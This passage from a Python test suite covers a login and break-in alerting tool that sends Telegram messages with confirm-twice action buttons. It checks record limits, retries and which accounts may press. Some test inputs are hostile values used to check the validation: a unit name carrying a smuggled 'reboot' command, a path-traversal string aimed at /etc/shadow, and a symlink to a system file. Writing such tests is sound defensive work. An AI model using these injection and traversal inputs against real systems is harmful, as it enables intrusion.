        self.assertEqual((lab.sent[-1][1], len(lab.records())), (None, 1))
        # ... and the first message's record has learned which key it was: "Not me" can lock it
        rec = lab.records()[code]
        self.assertEqual((rec["method"], rec["fp"], rec["msg"]), ("publickey", FP_A, 9))

    def test_several_logins_in_one_message(self):
        """a burst: one row per login with its account and time, for the first 4 that can have one; the last line once"""
        s = self.lab.sender()
        t = self.lab.clock.t
        self.lab.ssh(4200, user="root")
        self.lab.hook("su", "root", "5200", ruser="deploy", tty="pts/0", ruid="1000")
        self.lab.journal("pam_open", "5200", svc="su", user="root", ruser="deploy", byuid="1000")
        self.lab.ssh(4201, user="deploy", rhost="203.0.113.6")
        self.lab.console(282, user="auditor")
        for i in range(3):
            self.lab.ssh(4300 + i, user="www-data", rhost="203.0.113.%d" % (20 + i))
        self.lab.drain(s, 4)
        self.assertEqual(len(self.lab.sent), 1)
        text = self.lab.texts()[0]
        self.assertTrue(text.startswith("auto_sec login alerts: lab-host (7 logins)\n"))
        self.assertEqual(text.count("Buttons work for 24 hours."), 1)
        self.assertTrue(text.endswith(LAST))
        rows = self.lab.rows()
        when = hhmm(t)
        self.assertEqual([label for label, _data in rows], ["Not me: root " + when, "Not me: deploy " + when,
                                                            "Not me: auditor " + when, "Not me: www-data " + when])
        recs = self.lab.records()
        self.assertEqual(len(recs), 4)
        by_row = sorted(recs.values(), key=lambda r: r["row"])
        self.assertEqual([(r["row"], r["user"], r["pid"], r["label"], r["msg"]) for r in by_row],
                         [(0, "root", 4200, "Not me: root " + when, 1), (1, "deploy", 4201, "Not me: deploy " + when, 1),
                          (2, "auditor", 282, "Not me: auditor " + when, 1), (3, "www-data", 4300, "Not me: www-data " + when, 1)])
        self.assertEqual([data for _label, data in rows], ["a:" + r["code"] for r in by_row])
        # one login that can have a button next to one that cannot: still named, so nobody has to guess
        self.lab.ssh(4400, user="deploy")
        self.lab.hook("webmin", "root", "6400", tty="10000", rhost="198.51.100.7")
        self.lab.journal("web_login", "6401", svc="webmin", user="root", rhost="198.51.100.7")
        self.lab.drain(s, 4)
        self.assertTrue(self.lab.texts()[-1].startswith("auto_sec login alerts: lab-host (2 logins)\n"))
        self.assertEqual([label for label, _d in self.lab.rows()], ["Not me: deploy " + hhmm(self.lab.clock.t - 4)])

    def test_a_break_in_notice_gets_the_button_its_hint_names(self):
        """Stop <unit> for an alert about a service, Lock this key for one new SSH key, Not me for a login that looks around"""
        s = self.lab.sender()
        lab = self.lab
        t = int(lab.clock.t)
        lab.notice("exec", EXEC_TEXT, EXEC_SHORT, act="stop_unit", unit="web.service")
        lab.drain(s, 2)
        code = self.one_code()
        self.assertEqual(lab.sent, [("auto_sec break-in alert: lab-host\n" + EXEC_TEXT + LAST,
                                     {"inline_keyboard": [[{"text": "Stop web.service", "callback_data": "a:" + code}]]})])
        self.assertEqual(lab.records()[code], {
            "v": 1, "code": code, "kind": "stop_unit", "t": t, "made": t, "expires": t + 86400, "label": "Stop web.service",
            "about": "the service web.service", "msg": 1, "row": 0, "user": "", "pid": 0, "ses": "", "rhost": "", "method": "",
            "fp": "", "unit": "web.service"})
        lab.notice("place", PLACE_TEXT, PLACE_SHORT, act="lock_key", user="root", fp=FP_A)
        lab.drain(s, 2)
        rec = sorted(lab.records().values(), key=lambda r: r["msg"])[-1]
        self.assertEqual(lab.sent[-1], ("auto_sec break-in alert: lab-host\n" + PLACE_TEXT + LAST,
                                        {"inline_keyboard": [[{"text": "Lock this key", "callback_data": "a:" + rec["code"]}]]}))
        self.assertEqual((rec["kind"], rec["user"], rec["fp"], rec["about"], rec["pid"], rec["unit"], rec["msg"]),
                         ("lock_key", "root", FP_A, "the SSH key %s of root" % FP_A, 0, "", 2))
        # a login that looks around: the watcher names the session, the sender knows how that login came in
        lab.ssh(4101, method="publickey", fp=FP_B, keytype="RSA")
        lab.drain(s, 3)
        lab.notice("recon", RECON_TEXT, RECON_SHORT, act="not_me", user="root", ses="12", app="4101")
        lab.drain(s, 2)
        rec = sorted(lab.records().values(), key=lambda r: r["msg"])[-1]
        self.assertEqual(lab.sent[-1], ("auto_sec alert: lab-host\n" + RECON_TEXT + LAST,
                                        {"inline_keyboard": [[{"text": "Not me", "callback_data": "a:" + rec["code"]}]]}))
        self.assertEqual((rec["kind"], rec["user"], rec["pid"], rec["ses"], rec["rhost"], rec["method"], rec["fp"], rec["about"]),
                         ("not_me", "root", 4101, "12", "203.0.113.5", "publickey", FP_B,
                          "the login of root from 203.0.113.5 that looked around"))
        # a session the sender knows no login for: the button still ends that session
        lab.notice("recon", RECON_TEXT, RECON_SHORT, act="not_me", user="deploy", ses="c3")
        lab.drain(s, 2)
        rec = sorted(lab.records().values(), key=lambda r: r["msg"])[-1]
        self.assertEqual((rec["user"], rec["pid"], rec["ses"], rec["rhost"], rec["method"], rec["about"]),
                         ("deploy", 0, "c3", "", "", "the login of deploy that looked around"))
        self.assertEqual(len(lab.records()), 5)
        # a login on the console that looks around: the record says so (no key and no address belong to it)
        lab.console(282, user="deploy")
        lab.drain(s, 3)
        lab.notice("recon", RECON_TEXT, RECON_SHORT, act="not_me", user="deploy", ses="c5", app="282")
        lab.drain(s, 2)
        rec = sorted(lab.records().values(), key=lambda r: r["msg"])[-1]
        self.assertEqual((rec["user"], rec["pid"], rec["ses"], rec["rhost"], rec["method"], rec["fp"]), ("deploy", 282, "c5", "", "console", ""))

    def test_a_hint_that_does_not_fit_gives_no_button(self):
        """the hint is checked again: a unit that is never stopped, a key that is never locked, a value of the wrong shape, the wrong notice. The notice goes out as before"""
        self.lab.write_conf(never_stop="backup.service my-*.service", never_lock=FP_C)
        s = self.lab.sender()
        lab = self.lab
        n = 0
        for tag, text, hint in (
                # units that are never stopped: the built-in list, the owner's own, what is no service
                [("exec", EXEC_TEXT, {"act": "stop_unit", "unit": unit}) for unit in (
                    "ssh.service", "sshd.service", "ssh@0-203.0.113.9:22-203.0.113.5:4022.service", "sshd@3.service",
                    "systemd-journald.service", "systemd-logind.service", "dbus.service", "dbus-broker.service",
                    "user@1000.service", "getty@tty1.service", "serial-getty@ttyS0.service", "networking.service",
                    "NetworkManager.service", "network-manager.service", "cloud-init.service", "cloud-init-local.service",
                    "ufw.service", "fail2ban.service", "auditd.service", "auto-sec-alert.service", "auto-sec-buttons.service",
                    "dropbear.service", "console-getty.service", "container-getty@1.service", "wg-quick@wg0.service",
                    "tailscaled.service", "openvpn-server@office.service", "nftables.service", "netfilter-persistent.service",
                    "firewalld.service", "iptables.service", "ip6tables.service", "multipathd.service", "iscsid.service",
                    "open-iscsi.service", "lvm2-monitor.service", "zfs-zed.service",
                    "auto_sec-x.service", "backup.service", "my-app.service", "init.scope", "session-3.scope", "docker.socket",
                    "run-*.service", "-x.service", "a b.service", "web.service;reboot", "x" * 201 + ".service", "", ".service")]
                # keys: a quiet one, one the owner never locks, what is no fingerprint, an account name that is none
                + [("place", PLACE_TEXT, {"act": "lock_key", "user": user, "fp": fp}) for user, fp in (
                    ("root", QUIET_FP), ("root", FP_C), ("root", "MD5:aa:bb:cc"), ("root", FP_A + "x"), ("root", FP_A[:-1]),
                    ("root", ""), ("Root", FP_A), ("ro ot", FP_A), ("", FP_A), ("r" * 40, FP_A))]
                # a login that looks around, without an account, or with neither session nor process
                + [("recon", RECON_TEXT, hint) for hint in (
                    {"act": "not_me", "user": "root"}, {"act": "not_me", "ses": "12", "app": "4101"},
                    {"act": "not_me", "user": "root", "ses": "x12", "app": "0"}, {"act": "not_me", "user": "root", "app": "1"},
                    {"act": "not_me", "user": "root", "ses": "1234567890123", "app": "99999999"})]
                # the wrong notice for the action, an action nobody knows, a note, a result
                + [("exec", EXEC_TEXT, {"act": "lock_key", "user": "root", "fp": FP_A}),
                   ("place", PLACE_TEXT, {"act": "stop_unit", "unit": "web.service"}),
                   ("recon", RECON_TEXT, {"act": "stop_unit", "unit": "web.service"}),
                   ("exec", EXEC_TEXT, {"act": "reboot", "unit": "web.service"}), ("exec", EXEC_TEXT, {"unit": "web.service"}),
                   ("info", INFO_TEXT, {"act": "stop_unit", "unit": "web.service"}),
                   ("act", "a result", {"act": "stop_unit", "unit": "web.service"}),
                   # what the cage of a web app reports (0.10): only told, never a button
                   ("cage", "The cage of the web app shop refused:\n- start a program: /usr/bin/dash (1 time)",
                    {"act": "stop_unit", "unit": "auto-sec-cage-shop.service"}),
                   ("cage", "The cage of the web app shop refused:\n- network: connect inet stream",
                    {"act": "not_me", "user": "root", "ses": "12", "app": "4101"})]):
            lab.notice(tag, text, "", **hint)
            lab.drain(s, 2)
            n += 1
            self.assertEqual(len(lab.sent), n, (tag, hint))
            self.assertEqual(lab.sent[-1], ("%s: lab-host\n%s" % (mod.BREAKIN_HEAD[tag], text), None), (tag, hint))
        self.assertEqual(lab.records(), {})
        self.assertGreater(n, 50)
        # a notice whose file is damaged (it has no end): sent, without a button
        f = {"src": "notice", "kind": "breakin", "tag": "exec", "ts": str(int(lab.clock.t)), "act": "stop_unit",
             "unit": "web.service", "short": EXEC_SHORT, "text": EXEC_TEXT}
        lab.notice("exec", "", raw=b"v=1\0" + b"".join(("%s=%s" % kv).encode() + b"\0" for kv in f.items()))
        lab.drain(s, 8)
        self.assertEqual((lab.sent[-1], lab.records()), (("auto_sec break-in alert: lab-host\n" + EXEC_TEXT, None), {}))
        # and the same hint in a whole notice does give one
        lab.notice("exec", EXEC_TEXT, EXEC_SHORT, act="stop_unit", unit="web.service")
        lab.drain(s, 2)
        self.assertEqual(lab.rows(), [("Stop web.service", "a:" + self.one_code())])
        # a long unit name is cut in the label, not in the record
        unit = "a-service-with-a-very-long-name-that-goes-on-and-on.service"
        lab.notice("exec", EXEC_TEXT, EXEC_SHORT, act="stop_unit", unit=unit)
        lab.drain(s, 2)
        self.assertEqual(lab.rows()[0][0], "Stop a-service-with-a-very-long-name-that-...")
        self.assertEqual(sorted(r["unit"] for r in lab.records().values()), [unit, "web.service"])

    def test_the_record_is_written_before_the_message_and_a_retry_keeps_it(self):
        """the record is on the disk before the send, gets the message id after it, and a message that is tried again uses the same record"""
        s = self.lab.sender()
        down = {"error": "URLError", "retry": 0}
        self.lab.answers = [down, down, down]
        self.lab.ssh(4101)
        self.lab.step(s)
        code = self.one_code()
        first = self.lab.records()[code]
        self.assertEqual((self.lab.sent, first["msg"], first["made"]), ([], 0, int(T0)))
        self.lab.drain(s, 30)
        self.assertEqual(len(self.lab.sent), 1)
        self.assertEqual(len(self.lab.seen), 4)                                # four tries ...
        self.assertEqual(self.lab.seen, [{code: 0}] * 4)                       # ... each with the one record, and no id in it yet
        self.assertEqual(self.lab.rows(), [("Not me", "a:" + code)])
        rec = self.lab.records()[code]
        self.assertEqual(rec["msg"], 1)
        # its 24 hours begin when the message goes out (after 2 + 4 + 8 seconds of waiting), not at the first try
        self.assertEqual(rec["made"], int(T0) + 14)
        self.assertEqual(rec["expires"], rec["made"] + 86400)
        self.assertEqual({k: v for k, v in rec.items() if k not in ("msg", "made", "expires")},
                         {k: v for k, v in first.items() if k not in ("msg", "made", "expires")})
        # a second login joins a message that waits: the first keeps its record, and both get a name
        self.lab.answers = [down, down]
        self.lab.ssh(4102, user="deploy")
        self.lab.step(s, 2)
        one = [c for c in self.lab.records() if c != code][0]
        self.assertEqual(self.lab.records()[one]["label"], "Not me")
        self.lab.ssh(4103, user="www-data")
        self.lab.drain(s, 20)
        self.assertEqual(len(self.lab.sent), 2)
        when = hhmm(self.lab.records()[one]["t"])
        two = [c for c in self.lab.records() if c not in (code, one)][0]
        self.assertEqual(self.lab.rows(), [("Not me: deploy " + when, "a:" + one), ("Not me: www-data " + when, "a:" + two)])
        self.assertEqual([(self.lab.records()[c]["label"], self.lab.records()[c]["msg"], self.lab.records()[c]["row"])
                          for c in (one, two)], [("Not me: deploy " + when, 2, 0), ("Not me: www-data " + when, 2, 1)])
        # a restart between two tries: the alert that waits still has its record
        self.lab.answers = [down]
        self.lab.ssh(4104)
        self.lab.step(s, 3)
        kept = [c for c in self.lab.records() if c not in (code, one, two)]
        s.shutdown()
        s = self.lab.sender()
        self.lab.drain(s, 10)
        self.assertEqual(self.lab.rows(), [("Not me", "a:" + kept[0])])
        self.assertEqual(len(self.lab.records()), 4)

    def test_a_message_that_is_given_up_loses_its_records(self):
        """an alert that could not be sent and is kept as one line: its record is removed, there is no button to press"""
        s = self.lab.sender()
        down = {"error": "URLError", "retry": 0}
        self.lab.answers = [down] * 500
        self.lab.ssh(4101)
        self.lab.step(s)
        self.assertEqual(len(self.lab.records()), 1)
        self.lab.drain(s, 590, tick=5)
        self.assertEqual(len(self.lab.records()), 1)                           # still tried
        self.lab.drain(s, 30, tick=5)
        self.assertEqual((self.lab.records(), s.state["alerts"], s.state["unsent"]["count"]), ({}, [], 1))
        # a break-in notice is tried for a day with its whole text, and with its record
        self.lab.notice("exec", EXEC_TEXT, EXEC_SHORT, act="stop_unit", unit="web.service")
        self.lab.drain(s, 3600, tick=60)
        code = self.one_code()
        self.lab.answers = [down] * 5000
        self.lab.drain(s, 86400, tick=60)
        self.assertEqual((self.lab.records(), s.state["breakins"], s.state["unsent"]["count"]), ({}, [], 2))
        self.assertEqual(self.lab.sent, [])
        # what goes out in the end is the two lines, without a button
        self.lab.answers = []
        self.lab.drain(s, 120, tick=5)
        self.assertEqual(len(self.lab.sent), 1)
        self.assertEqual(self.lab.sent[0][1], None)
        self.assertIn(EXEC_SHORT, self.lab.sent[0][0])
        self.assertRegex(code, "^[0-9a-f]{32}$")

    def test_the_limits_of_the_records(self):
        """at most 200 records: the oldest go; a record is removed one day after its 24 hours; a button works for 24 hours"""
        s = self.lab.sender()
        self.assertEqual((mod.RECORDS_MAX, mod.BUTTON_LIFE, mod.RECORD_KEEP, mod.ROWS_MAX), (200, 86400, 86400, 4))
        first = None
        for i in range(205):
            self.lab.notice("exec", EXEC_TEXT, EXEC_SHORT, act="stop_unit", unit="web%d.service" % i)
            self.lab.drain(s, 2, tick=1)
            if i == 0:
                first = self.one_code()
            self.assertLessEqual(len(self.lab.records()), 200)
        recs = self.lab.records()
        self.assertEqual((len(recs), len(self.lab.sent)), (200, 205))
        self.assertEqual(sorted(int(r["unit"][3:-8]) for r in recs.values()), list(range(5, 205)))     # the five oldest went
        self.assertNotIn(first, recs)
        self.assertTrue(all(r["expires"] - r["made"] == 86400 for r in recs.values()))
        # what is in the folder and is no record stays: the sender removes only its own
        self.lab.write("/var/lib/auto-sec/detect/actions/README", "not a record\n")
        newest = max(r["expires"] for r in recs.values())
        self.lab.clock.t = newest + 86400 - 100                                # a day after the oldest stopped working
        self.lab.step(s)
        left = self.lab.records()
        self.assertTrue(0 < len(left) < 200, len(left))
        self.assertTrue(all(self.lab.clock.t - r["expires"] <= 86400 for r in left.values()))
        self.lab.step(s, 600)
        self.assertEqual(self.lab.records(), {})
        self.assertEqual(os.listdir(self.lab.actions), ["README"])
        # a record that is damaged, or no plain file, is no record
        for name, body in (("0" * 32, "{ not json"), ("1" * 32, '{"v": 2}'), ("2" * 32, "[]"), ("3" * 32, "x" * 9000)):
            self.lab.write("/var/lib/auto-sec/detect/actions/%s.json" % name, body)
            self.assertIsNone(mod.load_record(name))
        os.symlink("/etc/hostname", os.path.join(self.lab.actions, "4" * 32 + ".json"))
        self.assertIsNone(mod.load_record("4" * 32))
        self.assertIsNone(mod.load_record("../../state"))
        self.lab.step(s, 61)
        self.assertEqual(os.listdir(self.lab.actions), ["README"])

    def test_a_record_that_cannot_be_written_does_not_stop_the_alert(self):
        """the folder of the records cannot be written: the alert goes out, without a button and without the last line"""
        s = self.lab.sender()
        self.lab.write("/var/lib/auto-sec/detect/actions", "a file where the folder should be\n")
        self.lab.ssh(4101)
        t = self.lab.clock.t
        self.lab.step(s)
        self.assertEqual(self.lab.sent, [("auto_sec login alert: lab-host\nroot logged in over SSH with a PASSWORD\nfrom: 203.0.113.5\n"
                                          "time: %s\nseen by: login hook and journal" % mod.both_times(t), None)])

    def test_the_list_of_recent_logins(self):
        """logins.json: the last SSH and console logins, quiet or not, 200 at most and for 2 days; one entry per process id; sshd's late line is taken in"""
        s = self.lab.sender()
        lab = self.lab
        t = int(lab.clock.t)
        lab.ssh(4101, method="publickey", fp=FP_A, keytype="ED25519")
        lab.ssh(4103, user="deploy", rhost="198.51.100.7", method="publickey", fp=QUIET_FP, keytype="ED25519")      # quiet
        lab.console(281)
        lab.hook("su", "root", "5200", ruser="deploy", tty="pts/0", ruid="1000")
        lab.drain(s, 3)
        path = os.path.join(lab.state_dir, "logins.json")
        got = load(path)
        self.assertEqual(got["v"], 1)
        self.assertEqual(sorted(got["logins"], key=lambda x: x["pid"]), [
            {"t": t, "pid": 281, "user": "root", "rhost": "", "method": "console", "fp": "", "quiet": False},
            {"t": t, "pid": 4101, "user": "root", "rhost": "203.0.113.5", "method": "publickey", "fp": FP_A, "quiet": False},
            {"t": t, "pid": 4103, "user": "deploy", "rhost": "198.51.100.7", "method": "publickey", "fp": QUIET_FP, "quiet": True}])
        self.assertEqual(stat.S_IMODE(os.stat(path).st_mode), 0o600)
        # the same process id again: the older login under that number is over
        lab.clock.t += 3600
        again = int(lab.clock.t)
        lab.ssh(4101, user="deploy", rhost="203.0.113.77")
        lab.drain(s, 3)
        mine = [x for x in load(path)["logins"] if x["pid"] == 4101]
        self.assertEqual([(x["user"], x["rhost"], x["t"]) for x in mine], [("deploy", "203.0.113.77", again)])
        # sshd's line comes late and names a quiet key: the entry turns quiet
        lab.hook("sshd", "root", "4141", rhost="198.51.100.7")
        lab.drain(s, 3)
        self.assertEqual([(x["method"], x["quiet"]) for x in load(path)["logins"] if x["pid"] == 4141], [("", False)])
        lab.journal("accepted", "4141", svc="sshd", user="root", method="publickey", rhost="198.51.100.7", fp=QUIET_FP, keytype="ED25519")
        lab.drain(s, 4)
        self.assertEqual([(x["method"], x["fp"], x["quiet"]) for x in load(path)["logins"] if x["pid"] == 4141],
                         [("publickey", QUIET_FP, True)])
        # 2 days, and 200 at most
        lab.clock.t += 2 * 86400 + 60
        for i in range(210):
            lab.ssh(10000 + i, user="deploy", method="publickey", fp=QUIET_FP, keytype="ED25519")
            if i % 30 == 29:
                lab.drain(s, 3)
        lab.drain(s, 3)
        got = load(path)["logins"]
        self.assertEqual((len(got), min(x["pid"] for x in got), max(x["pid"] for x in got)), (200, 10010, 10209))
        # an odd file does not stop the sender
        lab.write("/var/lib/auto-sec/detect/logins.json", '{"logins": [5, {"pid": "x"}, {"pid": 7, "t": 1, "user": 9}, {"pid": true, "t": 5}]}')
        s = lab.sender()
        self.assertEqual(s.recent(), [{"t": 1, "pid": 7, "quiet": False, "user": "", "rhost": "", "method": "", "fp": ""}])
        lab.ssh(4999)
        lab.drain(s, 3)
        self.assertEqual([x["pid"] for x in load(path)["logins"]], [4999])

    def test_a_result_is_sent_and_counted_apart(self):
        """the result of a pressed button (a notice with the tag act) is a message of its own, and the daily message counts it apart from break-in alerts"""
        s = self.lab.sender()
        self.lab.notice("act", '"Stop web.service" was pressed for the service web.service.\n- web.service was stopped.',
                        '14:07 UTC button: "Stop web.service" was pressed')
        self.lab.notice("exec", EXEC_TEXT, EXEC_SHORT)
        self.lab.drain(s, 4)
        self.assertEqual(self.lab.sent[0], ('auto_sec: lab-host\n"Stop web.service" was pressed for the service web.service.\n'
                                            "- web.service was stopped.", None))
        self.assertEqual((s.state["buttons"]["pressed"], s.state["day"]["breakin"]), (1, 1))
        # the listener counted three presses it refused; two of them before the last daily message
        mod.write_json(os.path.join(self.lab.listen, "state.json"), {"refused": 3})
        s.state["buttons"]["refused_seen"] = 2
        assert mod.write_event("n", {"src": "notice", "kind": "alive"})
        self.lab.drain(s, 3)
        lines = self.lab.texts()[-1].split("\n")
        self.assertEqual(lines[-3:-1], ["- break-in alerts: 1; logins that looked around: 0",
                                        "- buttons pressed: 1; presses that were refused: 1"])
        self.assertEqual(s.state["buttons"], {"pressed": 0, "refused_seen": 3})                  # a new day
        s.save()
        self.assertEqual(mod.load_state()["buttons"], {"pressed": 0, "refused_seen": 3})
        # a state file with odd values there, or of 0.8 without them
        for body in ('{"buttons": 5}', '{"buttons": {"pressed": "x", "refused_seen": -4}}', "{}"):
            self.lab.write("/var/lib/auto-sec/detect/state.json", body)
            self.assertEqual(mod.load_state()["buttons"], {"pressed": 0, "refused_seen": 0})

    def test_what_the_watcher_writes_the_sender_reads(self):
        """the real watcher's notice with a hint, through the real queue: the sender makes the button from it"""
        watcher = load_program("auto_sec_breakin", BREAKIN)
        watcher.ROOT = self.lab.root
        try:
            self.assertTrue(watcher.write_notice("exec", EXEC_TEXT, EXEC_SHORT, self.lab.clock.t, watcher.stop_hint("web.service")))
            self.assertTrue(watcher.write_notice("exec", EXEC_TEXT, EXEC_SHORT, self.lab.clock.t, watcher.stop_hint("ssh.service")))
        finally:
            watcher.ROOT = ""
        s = self.lab.sender()
        self.lab.drain(s, 4)
        self.assertEqual([self.lab.rows(0), self.lab.rows(1)], [[("Stop web.service", "a:" + self.one_code())], None])
        self.assertEqual(self.lab.texts(), ["auto_sec break-in alert: lab-host\n" + EXEC_TEXT + LAST,
                                            "auto_sec break-in alert: lab-host\n" + EXEC_TEXT])


FIRST = "Press Yes within a minute to do it."
YES = "Working on it. The result comes as a message."
GONE = "This button no longer works."
LATE = "Too late. Press the button again."
NOTHING = "Nothing was done."
MANY = "Too many buttons at once. Try again in a minute."


def failed(code=0, retry=0, error=""):
    """What a call of Telegram returns when it did not work."""
    return False, {"error": error or "HTTP %d" % code, "retry": retry, "code": code}


class TestListener(Base):
    """The listener with a list in memory in the place of Telegram, and the lab's clock."""

    def setUp(self):
        super().setUp()
        self.code = self.lab.record()                      # "Not me" under message 4711
        self.lis = self.lab.listener()
        self.first = [("Not me", "a:" + self.code)]
        self.asks = [("Yes: Not me", "y:" + self.code), ("No", "n:" + self.code)]

    def press(self, data, **more):
        return self.lab.press(self.lis, data, **more)

    def test_a_press_and_its_two_taps(self):
        """the first tap asks, the second tap ("Yes" within a minute) writes the order: which button, who, when, and nothing else"""
        t = int(self.lab.clock.t)
        before = self.lab.read("/var/lib/auto-sec/detect/actions/%s.json" % self.code)
        self.assertEqual(self.press("a:" + self.code), ([(FIRST, False)], [self.asks]))
        self.assertEqual(self.lab.orders(), [])            # the first tap does nothing
        self.assertEqual(self.lis.state["armed"], {self.code: {"until": t + 60, "by": OWNER}})
        self.lab.clock.t += 20
        self.assertEqual(self.press("y:" + self.code), ([(YES, False)], [[]]))
        orders = self.lab.orders()
        self.assertEqual(len(orders), 1)
        name, raw = orders[0]
        self.assertRegex(name, r"^o\.[0-9]{13}-[0-9a-f]{12}\.ord$")
        self.assertEqual(name[2:15], "%013d" % ((t + 20) * 1000))
        self.assertEqual(raw, b"v=1\0code=" + self.code.encode() + b"\0by=111111111\0name=Alex\0ts=%d\0end=1\0" % (t + 20))
        self.assertEqual(stat.S_IMODE(os.stat(os.path.join(self.lab.orders_dir, name)).st_mode), 0o600)
        # what Telegram was told, word for word
        key = {"chat_id": "111111111", "message_id": 4711}
        self.assertEqual(self.lab.calls, [
            ("editMessageReplyMarkup", dict(key, reply_markup={"inline_keyboard": [
                [{"text": "Yes: Not me", "callback_data": "y:" + self.code}], [{"text": "No", "callback_data": "n:" + self.code}]]})),
            ("answerCallbackQuery", {"callback_query_id": "q101", "text": FIRST, "show_alert": False}),
            ("editMessageReplyMarkup", dict(key, reply_markup={"inline_keyboard": []})),
            ("answerCallbackQuery", {"callback_query_id": "q102", "text": YES, "show_alert": False})])
        st = self.lis.state
        self.assertEqual((st["pressed"], st["refused"], st["stale"], st["armed"], st["ordered"]),
                         (1, 0, 0, {}, {self.code: t + 20}))
        # it is written down at once, in the listener's own file
        on_disk = load(os.path.join(self.lab.listen, "state.json"))
        self.assertEqual((on_disk["ordered"], on_disk["pressed"], on_disk["day_pressed"], on_disk["day"]),
                         ({self.code: t + 20}, 1, 1, time.strftime("%Y-%m-%d", time.gmtime(t))))
        self.assertEqual(stat.S_IMODE(os.stat(os.path.join(self.lab.listen, "state.json")).st_mode), 0o600)
        # the record is the sender's: the listener did not touch it
        self.assertEqual(self.lab.read("/var/lib/auto-sec/detect/actions/%s.json" % self.code), before)

    def test_the_wrong_chat(self):
        """a press that does not come from the chat of the alerts: counted, not answered, nothing happens"""
        for chat in (-100999, OTHER, 0, 111111112, -OWNER):
            self.assertEqual(self.press("a:" + self.code, chat=chat), ([], []))
            self.assertEqual(self.press("y:" + self.code, chat=chat), ([], []))
        self.assertEqual((self.lab.calls, self.lab.orders(), self.lis.state["refused"], self.lis.state["armed"]), ([], [], 10, {}))

    def test_an_account_that_may_not_press(self):
        """an account that was not named: it is told so, with its own number, at most once a minute; nothing else happens"""
        text = "This Telegram account may not press auto_sec's buttons on lab-host. Its number is 222222222."
        self.assertEqual(self.press("a:" + self.code, who=OTHER), ([(text, True)], []))
        self.assertEqual(self.press("y:" + self.code, who=OTHER), ([], []))        # within the same minute: not again
        self.lab.clock.t += 59
        self.assertEqual(self.press("a:" + self.code, who=OTHER), ([], []))
        self.assertEqual(self.press("a:" + self.code, who=333333333),              # another account: its own answer
                         ([(text.replace("222222222", "333333333"), True)], []))
        self.lab.clock.t += 2
        self.assertEqual(self.press("n:" + self.code, who=OTHER), ([(text, True)], []))
        st = self.lis.state
        self.assertEqual((st["refused"], st["pressed"], st["armed"], st["ordered"], self.lab.orders()), (5, 0, {}, {}, []))
        self.assertLessEqual(len(text), 200)               # Telegram shows 200 characters of an answer
        # many accounts at once: no more than 200 are answered in a minute
        for n in range(250):
            self.press("a:" + self.code, who=400000000 + n)
        self.assertEqual(len([1 for m, _p in self.lab.calls if m == "answerCallbackQuery"]), 3 + 198)
        self.assertEqual(self.lis.state["refused"], 255)   # (every one of them is counted)
        # the owner's own press still counts
        self.assertEqual(self.press("a:" + self.code), ([(FIRST, False)], [self.asks]))

    def test_who_may_press(self):
        """the named accounts; without a name the chat itself when it is a private chat; in a group or a channel without a name: nobody"""
        def may(**conf):
            self.lab.write_conf(**conf)
            return sorted(mod.may_press(mod.load_conf()))
        self.assertEqual(may(chat=str(OWNER), users=""), [OWNER])
        self.assertEqual(may(chat=str(OWNER), users="222222222 333333333"), [222222222, 333333333])    # (then not the chat itself)
        self.assertEqual(may(chat=GROUP, users=""), [])
        self.assertEqual(may(chat=GROUP, users="222222222"), [222222222])
        self.assertEqual(may(chat=GROUP, users="abc -5 0 1.5 0x10 222222222 9" + "9" * 30), [222222222])
        self.assertEqual(may(chat="CHANGE_ME", users=""), [])
        # a group with nobody named: every press is refused, and the answer names the number to put in
        self.lab.write_conf(chat=GROUP, users="")
        self.lis = self.lab.listener()
        got = self.press("a:" + self.code)
        self.assertEqual(got, ([("This Telegram account may not press auto_sec's buttons on lab-host. Its number is 111111111.", True)], []))
        self.assertEqual(self.lab.orders(), [])
        # the owner names that number: now the press counts, in the group
        self.lab.write_conf(chat=GROUP, users=str(OWNER))
        self.lis = self.lab.listener()
        self.assertEqual(self.press("a:" + self.code), ([(FIRST, False)], [self.asks]))
        self.assertEqual(self.lab.calls[-2][1]["chat_id"], GROUP)
        self.assertEqual(self.press("y:" + self.code), ([(YES, False)], [[]]))
        self.assertEqual(self.press("a:" + self.code, who=OTHER)[1], [])
        self.assertEqual(len(self.lab.orders()), 1)

    def test_a_button_that_no_longer_works(self):
        """an unknown, malformed, expired or used code, a damaged record, another message: "This button no longer works", and the keyboard goes"""
        gone = ([(GONE, False)], [[]])
        lab = self.lab
        # (under message 4711 the one button that does work is put back: the keyboard is made from the records)
        for data in ("a:" + "0" * 32, "y:" + "0" * 32, "a:" + self.code.upper(), "x:" + self.code, "a:" + self.code + "0",
                     "a:" + self.code[:-1], "a: " + self.code, self.code, "", "a:", "a:../../../etc/shadow", "A:" + self.code,
                     "a:" + self.code + "\n", "stop ssh.service", "z" * 300):
            self.assertEqual(self.press(data), ([(GONE, False)], [self.first]), data)
        self.assertEqual(self.press("a:" + self.code, mid=4712), gone)             # not the message this button was sent with
        self.assertEqual(self.press("y:" + self.code, mid=1), gone)
        self.assertEqual(self.lis.state["stale"], 17)
        self.assertEqual(self.press("a:" + self.code), ([(FIRST, False)], [self.asks]))     # (the button itself still works)
        # a record whose message id is not known yet (0) takes a press from any message
        loose = lab.record(msg=0)
        self.assertEqual(self.press("a:" + loose, mid=77)[0], [(FIRST, False)])
        # used: the acting program has made its .done
        used = lab.record()
        lab.write("/var/lib/auto-sec/act/%s.done" % used, "x\n")
        self.assertEqual(self.press("a:" + used), ([(GONE, False)], [self.first]))  # (the other button of 4711 stays)
        # a damaged record
        bad = lab.record(msg=4800)
        lab.write("/var/lib/auto-sec/detect/actions/%s.json" % bad, "{ not json")
        self.assertEqual(self.press("a:" + bad, mid=4800), gone)
        # 24 hours: one second before the end it works, at the end it does not
        old = lab.record(msg=4900)
        lab.clock.t += 86399
        self.assertEqual(self.press("a:" + old, mid=4900)[0], [(FIRST, False)])
        lab.clock.t += 1
        self.assertEqual(self.press("y:" + old, mid=4900), gone)
        self.assertEqual(self.press("a:" + self.code), gone)
        self.assertEqual((lab.orders(), self.lis.state["pressed"]), ([], 0))

    def test_yes_counts_only_from_the_same_account_within_a_minute(self):
        """"Yes" without a first tap, from another account, or after more than a minute: "Too late", and the first keyboard is back"""
        self.lab.write_conf(users="%d %d" % (OWNER, OTHER))
        self.lis = self.lab.listener()
        late = ([(LATE, False)], [self.first])
        self.assertEqual(self.press("y:" + self.code), late)                       # never asked for
        self.assertEqual(self.press("a:" + self.code), ([(FIRST, False)], [self.asks]))
        self.assertEqual(self.press("y:" + self.code, who=OTHER), late)            # another account, though it may press
        self.assertEqual(self.press("y:" + self.code), late)                       # and the first tap is used up with it
        self.press("a:" + self.code)
        self.lab.clock.t += 61
